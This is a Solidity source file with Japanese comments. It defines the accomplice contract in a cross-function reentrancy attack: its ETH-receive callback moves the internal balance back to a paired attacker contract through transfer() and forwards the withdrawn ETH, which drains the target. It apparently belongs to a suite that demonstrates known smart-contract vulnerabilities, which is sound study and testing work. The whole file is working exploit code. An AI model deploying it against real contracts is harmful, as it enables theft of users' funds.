// SPDX-License-Identifier: MIT
// Accomplice contract for Reentrancy_cross_function attack
// Attacker が transfer() で内部残高を移し、Accomplice が withdrawBalance() で ETH 化して Attacker に返す
pragma solidity ^0.8.20;

import "./Reentrancy_cross_function_Attacker.sol";

contract Reentrancy_cross_function_Accomplice {
    IReentrancy_cross_function public target;
    address payable public attacker;
    uint256 public attackAmount;

    constructor(address _target, address payable _attacker) {
        target = IReentrancy_cross_function(_target);
        attacker = _attacker;
    }

    function setAttackAmount(uint256 _amount) external {
        attackAmount = _amount;
    }

    /// @notice Attacker から呼ばれ、内部残高を ETH に変換
    function doWithdraw() external {
        target.withdrawBalance();
    }

    /// @dev target の withdrawBalance() から ETH を受け取った時のコールバック
    ///      1. transfer(attacker, amount) で内部残高を Attacker に戻す（cross-function）
    ///      2. 受け取った ETH を Attacker に転送
    receive() external payable {
        _onEtherReceived();
    }

    /// @dev 0.4.x の call.value()("") は非空データを送るため fallback が呼ばれる
    fallback() external payable {
        _onEtherReceived();
    }

    function _onEtherReceived() internal {
        target.transfer(attacker, attackAmount);
        (bool ok,) = attacker.call{value: msg.value}("");
        require(ok);
    }
}
